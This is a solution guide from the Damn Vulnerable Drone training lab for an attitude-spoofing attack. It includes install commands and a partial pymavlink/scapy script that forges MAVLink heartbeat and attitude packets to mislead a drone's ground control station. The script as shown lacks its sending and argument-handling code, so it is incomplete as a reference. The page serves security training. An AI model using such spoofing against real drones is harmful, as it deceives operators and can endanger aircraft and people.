# Attitude Spoofing

**Category:** Protocol Tampering

**Tagline:** *Spoofing the drone's attitude data to mislead the Ground Control Station (GCS) about the drone's orientation and movements.*

**Source:** [Damn Vulnerable Drone Wiki](https://github.com/nicholasaleks/Damn-Vulnerable-Drone/wiki/Attitude-Spoofing)

---

## Description

Attitude spoofing involves sending false attitude data (pitch, roll, yaw) to the Ground Control Station (GCS) to mislead it about the drone's actual orientation and movements. This can cause the operator to make incorrect decisions based on the spoofed data.

---

## Resources

- [MAVLink Protocol](https://mavlink.io/en/)
- [PyMAVLink Documentation](https://mavlink.io/en/mavgen_python/)

---

## Solution Guide

### Step 1. Setup

Install required libraries:

```bash
sudo apt-get update
sudo apt-get install python3 python3-pip
pip3 install pymavlink scapy
```

### Step 2. Create the Script

Save the following code as `attitude-spoofing.py`:

```python
from pymavlink import mavutil
from scapy.all import *
import time
import sys
import random

def create_heartbeat():
    mav = mavutil.mavlink.MAVLink(None)
    mav.srcSystem = 1
    mav.srcComponent = 1
    return mav.heartbeat_encode(
        type=mavutil.mavlink.MAV_TYPE_QUADROTOR,
        autopilot=mavutil.mavlink.MAV_AUTOPILOT_ARDUPILOTMEGA,
        base_mode=mavutil.mavlink.MAV_MODE_FLAG_CUSTOM_MODE_ENABLED,
        custom_mode=3,
        system_status=mavutil.mavlink.MAV_STATE_ACTIVE,
        mavlink_version=3
    ).pack(mav)

def create_attitude_packet(mav, roll, pitch, yaw):
    return mav.attitude_encode(
        time_boot_ms=int(time.time() * 1000),
        roll=roll,
        pitch=pitch,
        yaw=yaw,
        rollspeed=0,
        pitchspeed=0,
        yawspeed=0
    ).pack(mav)
```

### Step 3. Run the Script

```bash
python3 attitude-spoofing.py --target <drone-ip> --port 14550
```
